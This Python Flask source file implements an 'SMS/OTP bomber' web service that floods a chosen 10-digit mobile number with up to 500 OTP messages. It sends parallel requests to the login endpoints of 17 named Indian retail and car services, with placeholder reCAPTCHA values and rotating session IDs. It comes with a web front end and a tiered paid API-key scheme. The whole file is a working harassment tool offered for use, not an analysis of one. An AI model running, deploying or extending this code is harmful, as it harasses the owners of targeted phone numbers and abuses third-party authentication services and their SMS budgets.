from flask import Flask, request, jsonify
import requests
import json
import time
import uuid
import threading
from datetime import datetime, timedelta
from concurrent.futures import ThreadPoolExecutor, as_completed
import os

app = Flask(__name__)

CREDIT = "@BRONX_ULTRA"
DEVELOPER = "@BRONX_ULTRA"

# ============ 🔐 KEY DATABASE ============
KEYS_DB = {
    "demo1": {
        "expiry": "2099-12-31",
        "type": "Demo",
        "limit": 10,
        "daily_usage": {}
    },
    "primum11": {
        "expiry": (datetime.now() + timedelta(days=30)).strftime('%Y-%m-%d'),
        "type": "Premium",
        "limit": "unlimited",
        "daily_usage": {}
    },
    "diamond22": {
        "expiry": (datetime.now() + timedelta(days=30)).strftime('%Y-%m-%d'),
        "type": "Diamond",
        "limit": "unlimited",
        "daily_usage": {}
    },
    "diamond33": {
        "expiry": (datetime.now() + timedelta(days=30)).strftime('%Y-%m-%d'),
        "type": "Diamond",
        "limit": "unlimited",
        "daily_usage": {}
    },
    "diamond44": {
        "expiry": (datetime.now() + timedelta(days=30)).strftime('%Y-%m-%d'),
        "type": "Diamond",
        "limit": "unlimited",
        "daily_usage": {}
    }
}

def verify_key(key):
    if not key:
        return {"valid": False, "error": "🔑 API Key required!"}
    if key not in KEYS_DB:
        return {"valid": False, "error": "❌ Invalid API Key!"}
    
    key_data = KEYS_DB[key]
    expiry_date = datetime.strptime(key_data['expiry'], '%Y-%m-%d')
    
    if datetime.now() > expiry_date:
        return {"valid": False, "error": "⏰ Key expired!"}
    
    if key_data['limit'] != "unlimited":
        today = datetime.now().strftime('%Y-%m-%d')
        if today not in key_data['daily_usage']:
            key_data['daily_usage'][today] = 0
        if key_data['daily_usage'][today] >= key_data['limit']:
            return {"valid": False, "error": f"📊 Daily limit ({key_data['limit']}) reached!"}
        key_data['daily_usage'][today] += 1
    
    return {"valid": True, "type": key_data['type']}


# ============ 🚀 SUPER FAST API CALLS ============
API_CONFIGS = [
    {
        "name": "ShoppersStop",
        "url": "https://api-v1.shoppersstop.com/v2/olg/sendOTP",
        "method": "POST",
        "json": lambda n: {"mobile": n, "type": "SIGNIN_WITH_MOBILE"},
        "headers": {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}
    },
    {
        "name": "Lifestyle",
        "url": "https://www.lifestylestores.com/in/en/mobilelogin/sendOTP",
        "method": "POST",
        "data": lambda n: json.dumps({"signInMobile": f"+91{n}"}),
        "headers": {"User-Agent": "Mozilla/5.0", "content-type": "application/json;"}
    },
    {
        "name": "Pantaloons",
        "url": "https://apigateway.pantaloons.com/common/sendOTP",
        "method": "POST",
        "json": lambda n: {"brand": "pantaloons", "mobile": n, "mode": "verify", "version": 3.4, "deviceType": "mobile", "deviceId": str(uuid.uuid4())},
        "headers": {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}
    },
    {
        "name": "CarWale",
        "url": "https://www.carwale.com/api/user/login/otp-request/",
        "method": "POST",
        "json": lambda n: {"mobileNo": n, "sourceModule": 14},
        "headers": {"User-Agent": "Mozilla/5.0", "serverdomain": "CarWale", "content-type": "application/json;charset=UTF-8"}
    },
    {
        "name": "Spinny",
        "url": "https://api.spinny.com/api/c/user/otp-request/v6/",
        "method": "POST",
        "json": lambda n: {"contact_number": n, "whatsapp": False, "code_len": 4, "g-recaptcha-response": "test"},
        "headers": {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json", "platform": "mweb_android"}
    },
    {
        "name": "Maruti_TrueValue",
        "url": "https://www.marutisuzukitruevalue.com/app-service/api/v1/authenticate/send/otp",
        "method": "POST",
        "json": lambda n: {"mobile": n},
        "headers": {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}
    },
    {
        "name": "AutoCar_India",
        "url": "https://api.autocarindia.com/send-otp/",
        "method": "POST",
        "json": lambda n: {"mobile_number": n, "otp_type": "login"},
        "headers": {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}
    },
    {
        "name": "Cars24",
        "url": "https://auth.cars24.com/oauth2/otp/generate",
        "method": "POST",
        "json": lambda n: {"flow_token": str(uuid.uuid4()).replace('-',''), "method_id": "PHONE_OTP", "identifier": f"+91{n}"},
        "headers": {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}
    },
    {
        "name": "Hindustan_Times",
        "url": "https://accounts.hindustantimes.com/v2/mobile/otp",
        "method": "POST",
        "json": lambda n: {"cellNumber": f"91{n}", "referrer": "ha", "authorization": "test"},
        "headers": {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json", "x-platform": "WEB"}
    },
    {
        "name": "ParkPlus",
        "url": "https://user-service.parkplus.io/api/v1/user/b2c/otp/send/",
        "method": "POST",
        "json": lambda n: {"phone_number": n},
        "headers": {"User-Agent": "Mozilla/5.0", "content-type": "application/json;charset=UTF-8", "platform": "web"}
    },
    {
        "name": "CarAndBike",
        "url": "https://www.carandbike.com/my-account",
        "method": "POST",
        "data": lambda n: {'_1_LeadForm[mobile]': n, '_1_LeadForm[id_source]': '100', '_1_LeadForm[id_city]': '877'},
        "headers": {"User-Agent": "Mozilla/5.0", "Accept": "text/x-component"}
    },
    {
        "name": "Limeroad",
        "url": "https://www.limeroad.com/auth/resend_otp",
        "method": "POST",
        "json": lambda n: {"user_id": n, "ruid": str(uuid.uuid4())},
        "headers": {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}
    },
    {
        "name": "BigBasket",
        "url": "https://www.bigbasket.com/member-tdl/v3/member/otp",
        "method": "POST",
        "json": lambda n: {"identifier": n, "referrer": "unified_login", "recaptchaToken": "test"},
        "headers": {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}
    },
    {
        "name": "Zepto",
        "url": "https://bff-gateway.zepto.com/api/v1/user/customer/send-otp-sms/",
        "method": "POST",
        "json": lambda n: {"mobileNumber": n, "countryCode": "+91"},
        "headers": {"User-Agent": "Mozilla/5.0", "content-type": "application/json; charset=UTF-8", "platform": "WEB"}
    },
    {
        "name": "Metro_Shoes",
        "url": "https://cart.metroshoes.net/api/v1/customer/send-otp",
        "method": "POST",
        "data": lambda n: {'phone': n, 'reCaptchaToken': 'test'},
        "headers": {"User-Agent": "Mozilla/5.0"}
    },
    {
        "name": "Asian_Footwears",
        "url": "https://track-api.asianfootwears.com/api/v1/auth/phone/",
        "method": "GET",
        "params": lambda n: {'mobile': n, 'platform': 'shiprocket'},
        "headers": {"User-Agent": "Mozilla/5.0"}
    },
    {
        "name": "GoKwik",
        "url": "https://gkx.gokwik.co/v4/auth/otp/login/trigger",
        "method": "POST",
        "json": lambda n: {"phone": n, "country": "IN"},
        "headers": {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json", "gk-platform": "shopify"}
    }
]


def fire_api(api_config, number, session):
    """Single API call with unique session"""
    try:
        name = api_config["name"]
        url = api_config["url"]
        method = api_config["method"]
        headers = api_config["headers"].copy()
        
        # Add unique session identifier
        headers['x-session-id'] = str(session)
        
        kwargs = {"headers": headers, "timeout": 5}  # 5 sec timeout for speed
        
        if "json" in api_config:
            kwargs["json"] = api_config["json"](number)
        elif "data" in api_config:
            kwargs["data"] = api_config["data"](number)
        elif "params" in api_config:
            kwargs["params"] = api_config["params"](number)
        
        start = time.time()
        
        if method == "GET":
            r = requests.get(url, **kwargs)
        else:
            r = requests.post(url, **kwargs)
        
        elapsed_ms = round((time.time() - start) * 1000)
        
        if r.status_code in [200, 201, 202, 204]:
            return {"api": name, "success": True, "speed_ms": elapsed_ms, "status": r.status_code}
        else:
            return {"api": name, "success": False, "status": r.status_code}
            
    except requests.exceptions.Timeout:
        return {"api": api_config.get("name", "Unknown"), "success": False, "error": "timeout"}
    except:
        return {"api": api_config.get("name", "Unknown"), "success": False, "error": "failed"}


@app.after_request
def add_cors(response):
    response.headers['Access-Control-Allow-Origin'] = '*'
    response.headers['Access-Control-Allow-Methods'] = 'GET, OPTIONS'
    response.headers['Access-Control-Allow-Headers'] = 'Content-Type'
    return response


# ============ HOME PAGE ============
@app.route('/')
def home():
    return f'''<!DOCTYPE html>
<html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>BRONX COUNTER BOMBER</title>
<style>
*{{margin:0;padding:0;box-sizing:border-box}}
body{{background:#000a14;color:#d0d8f0;font-family:'Courier New',monospace;min-height:100vh;display:flex;justify-content:center;align-items:center;padding:20px}}
.card{{background:rgba(5,15,35,.95);border:2px solid rgba(255,0,85,.2);border-radius:20px;padding:30px;max-width:600px;width:100%;text-align:center}}
h1{{font-size:24px;background:linear-gradient(90deg,#ff0055,#ff8800);-webkit-background-clip:text;-webkit-text-fill-color:transparent}}
.box{{background:rgba(0,0,0,.6);border:1px solid rgba(255,0,85,.1);border-radius:12px;padding:15px;margin:12px 0;text-align:left}}
code{{color:#ff8800;font-size:11px;display:block;margin:8px 0;background:rgba(0,0,0,.5);padding:10px;border-radius:8px}}
input{{width:100%;padding:12px;background:rgba(0,0,0,.7);border:1px solid rgba(255,0,85,.2);border-radius:8px;color:#fff;font-size:14px;outline:none;margin:6px 0}}
input:focus{{border-color:#ff0055}}
button{{width:100%;padding:14px;background:linear-gradient(135deg,#ff0055,#cc0044);color:#fff;border:none;border-radius:10px;font-weight:700;cursor:pointer;font-size:14px;margin:8px 0}}
button:hover{{transform:scale(1.02);box-shadow:0 0 30px rgba(255,0,85,.4)}}
.result{{background:rgba(0,0,0,.7);border:1px solid rgba(255,136,0,.2);border-radius:10px;padding:15px;margin-top:15px;text-align:left;display:none;max-height:500px;overflow:auto}}
.result.show{{display:block}}
pre{{color:#ff8800;font-size:10px;white-space:pre-wrap}}
.loading{{color:#ffb400;animation:blink 1s infinite}}
@keyframes blink{{50%{{opacity:0.5}}}}
</style></head>
<body>
<div class="card">
<h1>💣 BRONX COUNTER BOMBER</h1>
<p style="color:#888;font-size:11px;margin:10px 0">17 APIs • Counter Based • Rocket Speed 🚀</p>

<div class="box">
<p style="color:#ff0055;font-weight:700">🔑 API Key</p>
<input type="text" id="apiKey" placeholder="Enter your API key...">
</div>

<div class="box">
<p style="color:#ff8800;font-weight:700">📱 Mobile Number</p>
<input type="number" id="number" placeholder="9876543210">
</div>

<div class="box">
<p style="color:#ff0055;font-weight:700">🔢 Counter (Total Requests)</p>
<input type="number" id="counter" value="100" min="1" max="500">
<p style="color:#888;font-size:9px;margin-top:5px">100 = 100 OTP requests across all APIs</p>
</div>

<button onclick="startBombing()">💣 START COUNTER BOMBER</button>

<div class="result" id="result"><pre id="resultData"></pre></div>
<p style="color:#555;font-size:9px;margin-top:15px">{CREDIT} | COUNTER BOMBER v1.0</p>
</div>
<script>
async function startBombing(){{
var k=document.getElementById('apiKey').value.trim();if(!k)return alert('API Key required!');
var n=document.getElementById('number').value.trim();if(!n||n.length!=10)return alert('Valid 10 digit number!');
var c=document.getElementById('counter').value||'100';
var d=document.getElementById('result'),p=document.getElementById('resultData');
d.classList.add('show');p.className='loading';
p.textContent='💣 STARTING COUNTER BOMBER...\\n\\n📱 Target: '+n+'\\n🔢 Counter: '+c+' requests\\n📡 17 APIs attacking...\\n\\n⏳ Sending '+c+' OTPs... Please wait...';
try{{
var r=await fetch('/counter?key='+encodeURIComponent(k)+'&number='+n+'&counter='+c);
var j=await r.json();p.className='';p.style.color='#ff8800';p.textContent=JSON.stringify(j,null,2)
}}catch(e){{p.className='';p.style.color='#ff3366';p.textContent='Error: '+e.message}}
}}
</script>
</body></html>'''


# ============ 💣 COUNTER BOMBER ENDPOINT ============
@app.route('/counter')
def counter_bomber():
    key = request.args.get('key', '').strip()
    
    key_check = verify_key(key)
    if not key_check['valid']:
        return jsonify({"success": False, "error": key_check['error'], "credit": CREDIT}), 401
    
    number = request.args.get('number', '').strip()
    counter = request.args.get('counter', '100').strip()
    
    if not number or not number.isdigit() or len(number) != 10:
        return jsonify({"success": False, "error": "Valid 10 digit number required!", "credit": CREDIT}), 400
    
    try:
        counter = max(1, min(int(counter), 500))
    except:
        counter = 100
    
    start_time = time.time()
    
    # Results tracking
    success_count = 0
    failed_count = 0
    api_hits = {}
    speeds = []
    
    # Create task list - distribute counter across all APIs
    total_apis = len(API_CONFIGS)
    tasks = []
    
    for i in range(counter):
        api_index = i % total_apis  # Rotate through all APIs
        session_id = f"{uuid.uuid4().hex[:8]}"  # Unique session per request
        tasks.append((API_CONFIGS[api_index], session_id))
    
    # Fire all requests in parallel - ROCKET SPEED
    with ThreadPoolExecutor(max_workers=50) as executor:
        futures = {executor.submit(fire_api, config, number, session): config["name"] 
                   for config, session in tasks}
        
        for future in as_completed(futures):
            try:
                result = future.result(timeout=10)
                api_name = result.get("api", "Unknown")
                
                if result.get("success"):
                    success_count += 1
                    if api_name not in api_hits:
                        api_hits[api_name] = 0
                    api_hits[api_name] += 1
                    if "speed_ms" in result:
                        speeds.append(result["speed_ms"])
                else:
                    failed_count += 1
            except:
                failed_count += 1
    
    elapsed = round(time.time() - start_time, 2)
    avg_speed = round(sum(speeds) / len(speeds)) if speeds else 0
    
    # Build response
    response = {
        "status": "✅ Working",
        "success": True,
        "target": number,
        "counter": counter,
        "total_apis_available": total_apis,
        "total_requests_sent": success_count + failed_count,
        "successful": success_count,
        "failed": failed_count,
        "success_rate": f"{round((success_count/(success_count+failed_count))*100, 1)}%" if (success_count+failed_count) > 0 else "0%",
        "speed": {
            "total_time_seconds": elapsed,
            "avg_api_speed_ms": avg_speed,
            "speed_per_second": f"{round((success_count+failed_count)/elapsed, 1)} req/sec" if elapsed > 0 else "N/A",
            "message": f"🚀 Rocket Speed - {avg_speed}ms per API"
        },
        "apis_hit": api_hits,
        "top_apis": sorted(api_hits.items(), key=lambda x: x[1], reverse=True)[:5],
        "credit": CREDIT,
        "by": CREDIT
    }
    
    return jsonify(response)


# ============ HEALTH CHECK ============
@app.route('/health')
def health():
    return jsonify({
        "status": "✅ Online",
        "version": "COUNTER BOMBER v1.0",
        "total_apis": len(API_CONFIGS),
        "endpoint": "/counter?key=KEY&number=MOBILE&counter=100",
        "credit": CREDIT
    })


@app.errorhandler(404)
def not_found(e):
    return jsonify({"error": "Not found", "home": "/", "credit": CREDIT}), 404


if __name__ == '__main__':
    port = int(os.environ.get('PORT', 10000))
    print(f"💣 COUNTER BOMBER :{port} | {len(API_CONFIGS)} APIs | ROCKET SPEED")
    app.run(host='0.0.0.0', port=port)
